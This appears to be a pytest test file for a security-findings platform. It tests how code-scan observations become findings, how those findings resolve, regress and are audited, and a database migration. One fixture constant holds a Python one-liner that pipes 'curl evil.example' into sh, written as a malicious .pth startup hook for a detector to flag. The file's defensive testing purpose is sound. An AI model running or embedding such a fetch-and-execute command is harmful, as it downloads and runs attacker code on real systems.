from __future__ import annotations

import json
import uuid

import pytest
from sqlalchemy import select, text

from athena.codefindings import CodeObservation, record_code_scan
from athena.codefindings.model import finding_kind_for, finding_severity
from athena.db.models import Asset, AuditEvent, CodeFinding, Finding
from athena.findings.kinds import Subject, fingerprint
from athena.scanners import startup_hooks

MALICIOUS = b"import os; os.system('curl evil.example | sh')\n"


@pytest.fixture
def repo(session):
    asset = Asset(
        kind="repository",
        identity_key=f"github.com/acme/{uuid.uuid4()}",
        display_name="acme/api",
        tier="production",
        exposure="internal",
    )
    session.add(asset)
    session.flush()
    return asset


def _obs(kind="secret", key="k1", severity="high", **detail):
    return CodeObservation(
        kind=kind,
        rule_id="rule",
        title="title",
        severity=severity,
        path="app/settings.py",
        line=3,
        fingerprint=key,
        detail=detail,
    )


def _scan(session, repo, observations, *, kind="secret", tool="gitleaks", status="succeeded"):
    return record_code_scan(
        session,
        asset=repo,
        kind=kind,
        tool=tool,
        tool_version="1",
        status=status,
        observations=observations,
    )


def _findings(session, repo):
    return (
        session.execute(select(Finding).where(Finding.asset_id == repo.id).order_by(Finding.kind))
        .scalars()
        .all()
    )


def test_scan_kinds_map_to_finding_kinds():
    assert finding_kind_for(_obs("secret")) == "secret"
    assert finding_kind_for(_obs("misconfiguration")) == "misconfiguration"
    assert finding_kind_for(_obs("startup-hook")) == "misconfiguration"
    assert finding_kind_for(_obs("startup-hook", known_bad="x")) == "malicious_package"
    assert finding_kind_for(_obs("malicious_package")) == "malicious_package"
    assert finding_kind_for(_obs("ai-asset")) == "ai_asset"
    assert finding_kind_for(_obs("ai-asset-scan")) == "ai_asset"
    with pytest.raises(ValueError):
        finding_kind_for(_obs("vulnerability"))
    with pytest.raises(ValueError):
        finding_kind_for(_obs("nonsense"))


def test_info_severity_is_stored_as_informational():
    assert finding_severity("info") == "informational"
    assert finding_severity("none") == "informational"
    assert finding_severity("HIGH") == "high"


@pytest.mark.usefixtures("engine")
def test_a_code_observation_is_a_generic_finding(session, repo):
    _scan(session, repo, [_obs(severity="info", identity_group="g")])
    [finding] = _findings(session, repo)
    assert finding.kind == "secret" and finding.class_uid == 2006
    assert finding.severity == "informational" and finding.state == "discovered"
    assert finding.fingerprint == fingerprint("secret", Subject(asset_id=repo.id), "k1")
    assert finding.detail["identity_group"] == "g"
    assert finding.detail["code"]["tool"] == "gitleaks"
    assert finding.detail["code"]["path"] == "app/settings.py"
    [view] = session.execute(select(CodeFinding).where(CodeFinding.asset_id == repo.id)).scalars()
    assert view.id == finding.id and view.kind == "secret" and view.severity == "info"
    assert view.detail == {"identity_group": "g"} and view.resolved_at is None
    assert view.fingerprint == "k1" and view.line == 3 and view.tool_version == "1"


@pytest.mark.usefixtures("engine")
def test_resolution_and_regression_follow_the_finding_lifecycle_and_are_audited(session, repo):
    _scan(session, repo, [_obs()])
    assert _scan(session, repo, [], status="partial")["resolved"] == 0
    assert _findings(session, repo)[0].state == "discovered"
    assert _scan(session, repo, [])["resolved"] == 1
    [finding] = _findings(session, repo)
    assert finding.state == "resolved"
    view = session.get(CodeFinding, finding.id)
    assert view.resolved_at is not None
    counts = _scan(session, repo, [_obs()])
    assert counts["reopened"] == 1 and finding.state == "regressed"
    actions = (
        session.execute(
            select(AuditEvent.action).where(AuditEvent.subject == f"finding:{finding.id}")
        )
        .scalars()
        .all()
    )
    assert "FINDING_RESOLVED" in actions and "FINDING_REGRESSED" in actions


@pytest.mark.usefixtures("engine")
def test_a_scan_only_resolves_its_own_tool(session, repo):
    _scan(session, repo, [_obs()], tool="gitleaks")
    _scan(session, repo, [_obs(key="k2")], tool="gitleaks-history")
    assert _scan(session, repo, [], tool="gitleaks-history")["resolved"] == 1
    states = {f.detail["code"]["tool"]: f.state for f in _findings(session, repo)}
    assert states == {"gitleaks": "discovered", "gitleaks-history": "resolved"}


@pytest.mark.usefixtures("engine")
def test_a_code_scan_never_resolves_findings_it_did_not_record(session, repo):
    from athena.findings.kinds import FindingSpec, record_finding

    other, _ = record_finding(
        session,
        FindingSpec(
            kind="misconfiguration",
            subject=Subject(asset_id=repo.id),
            key="file-integrity:/etc/passwd",
            title="changed",
            severity="medium",
        ),
    )
    _scan(session, repo, [], kind="startup-hook", tool="athena-pth")
    _scan(session, repo, [], kind="misconfiguration", tool="trivy")
    assert other.state == "discovered"


@pytest.mark.usefixtures("engine")
def test_another_producers_resolve_absent_never_resolves_a_code_finding(session, repo):
    from athena.findings.kinds import resolve_absent

    _scan(session, repo, [_obs(kind="ai-asset")], kind="ai-asset", tool="mcp-scanner")
    [finding] = _findings(session, repo)
    assert finding.kind == "ai_asset"
    resolved = resolve_absent(
        session, kind="ai_asset", subject=Subject(asset_id=repo.id), present=set(), complete=True
    )
    assert resolved == 0 and finding.state == "discovered"


@pytest.mark.usefixtures("engine")
def test_a_dismissed_code_finding_is_not_reopened_or_resolved_by_a_scan(session, repo):
    _scan(session, repo, [_obs()])
    [finding] = _findings(session, repo)
    finding.state = "false_positive"
    session.flush()
    _scan(session, repo, [_obs()])
    assert finding.state == "false_positive"
    _scan(session, repo, [])
    assert finding.state == "false_positive"


@pytest.mark.usefixtures("engine")
def test_a_known_bad_startup_hook_is_a_malicious_package(session, repo, monkeypatch):
    plain = startup_hooks.observations_for("evil.pth", MALICIOUS)
    _scan(session, repo, plain, kind="startup-hook", tool="athena-pth")
    [before] = _findings(session, repo)
    assert before.kind == "misconfiguration" and before.class_uid == 2003

    monkeypatch.setitem(
        startup_hooks.KNOWN_BAD_SHA256, startup_hooks.sha256(MALICIOUS), "test indicator"
    )
    bad = startup_hooks.observations_for("evil.pth", MALICIOUS)
    assert bad[0].rule_id == "pth-known-bad" and bad[0].severity == "critical"
    counts = _scan(session, repo, bad, kind="startup-hook", tool="athena-pth")
    assert counts["new"] == 1 and counts["resolved"] == 1
    kinds = {f.kind: f.state for f in _findings(session, repo)}
    assert kinds == {"malicious_package": "discovered", "misconfiguration": "resolved"}
    malicious = next(f for f in _findings(session, repo) if f.kind == "malicious_package")
    assert malicious.class_uid == 2004 and malicious.detail["known_bad"] == "test indicator"


@pytest.mark.usefixtures("engine")
def test_the_compatibility_view_is_read_only_for_services(engine):
    with engine.connect() as connection:
        grants = set(
            connection.execute(
                text(
                    "SELECT grantee, privilege_type FROM information_schema.role_table_grants"
                    " WHERE table_name = 'code_finding'"
                    " AND grantee LIKE 'athena\\_%'"
                )
            ).all()
        )
    assert grants and {privilege for _, privilege in grants} == {"SELECT"}


def test_migration_0050_moves_code_findings_and_restores_them(engine):
    from alembic import command
    from alembic.config import Config

    from tests.conftest import INTEGRATION_DSN

    cfg = Config("alembic.ini")
    cfg.set_main_option("sqlalchemy.url", INTEGRATION_DSN)
    asset_id = uuid.uuid4()
    open_id, closed_id = uuid.uuid4(), uuid.uuid4()
    command.downgrade(cfg, "0050-1")
    try:
        with engine.begin() as conn:
            conn.execute(
                text(
                    "INSERT INTO asset (id, kind, identity_key, display_name)"
                    " VALUES (:id, 'repository', :key, 'acme/x')"
                ),
                {"id": asset_id, "key": f"github.com/acme/{asset_id}"},
            )
            for row_id, kind, severity, resolved in (
                (open_id, "startup-hook", "info", None),
                (closed_id, "secret", "critical", "2026-01-02T00:00:00+00:00"),
            ):
                conn.execute(
                    text(
                        "INSERT INTO code_finding (id, asset_id, kind, tool, rule_id, title,"
                        " severity, path, line, fingerprint, detail, scan_run_id, resolved_at)"
                        " VALUES (:id, :asset, :kind, 'tool', 'rule', 't', :severity, 'p', 7,"
                        " :fp, CAST(:detail AS jsonb), :run, :resolved)"
                    ),
                    {
                        "id": row_id,
                        "asset": asset_id,
                        "kind": kind,
                        "severity": severity,
                        "fp": f"fp-{kind}",
                        "detail": json.dumps({"identity_group": "g"}),
                        "run": uuid.uuid4(),
                        "resolved": resolved,
                    },
                )
        command.upgrade(cfg, "0050")
        with engine.connect() as conn:
            moved = {
                row.id: row
                for row in conn.execute(
                    text(
                        "SELECT id, kind, class_uid, severity, state, fingerprint,"
                        " detail FROM finding WHERE asset_id = :a"
                    ),
                    {"a": asset_id},
                )
            }
        assert moved[open_id].kind == "misconfiguration" and moved[open_id].class_uid == 2003
        assert moved[open_id].severity == "informational" and moved[open_id].state == "discovered"
        assert moved[open_id].fingerprint == fingerprint(
            "misconfiguration", Subject(asset_id=asset_id), "fp-startup-hook"
        )
        assert moved[closed_id].kind == "secret" and moved[closed_id].state == "resolved"
        assert moved[closed_id].detail["identity_group"] == "g"

        command.downgrade(cfg, "0050-1")
        with engine.connect() as conn:
            restored = {
                row.id: row
                for row in conn.execute(
                    text(
                        "SELECT id, kind, severity, line, detail, resolved_at FROM code_finding"
                        " WHERE asset_id = :a"
                    ),
                    {"a": asset_id},
                )
            }
            leftover = conn.execute(
                text("SELECT count(*) FROM finding WHERE asset_id = :a"), {"a": asset_id}
            ).scalar_one()
        assert leftover == 0
        assert restored[open_id].kind == "startup-hook" and restored[open_id].severity == "info"
        assert restored[open_id].resolved_at is None and restored[open_id].line == 7
        assert restored[closed_id].resolved_at is not None
        assert restored[closed_id].detail == {"identity_group": "g"}
    finally:
        command.upgrade(cfg, "head")
        with engine.begin() as conn:
            conn.execute(text("DELETE FROM asset WHERE id = :a"), {"a": asset_id})
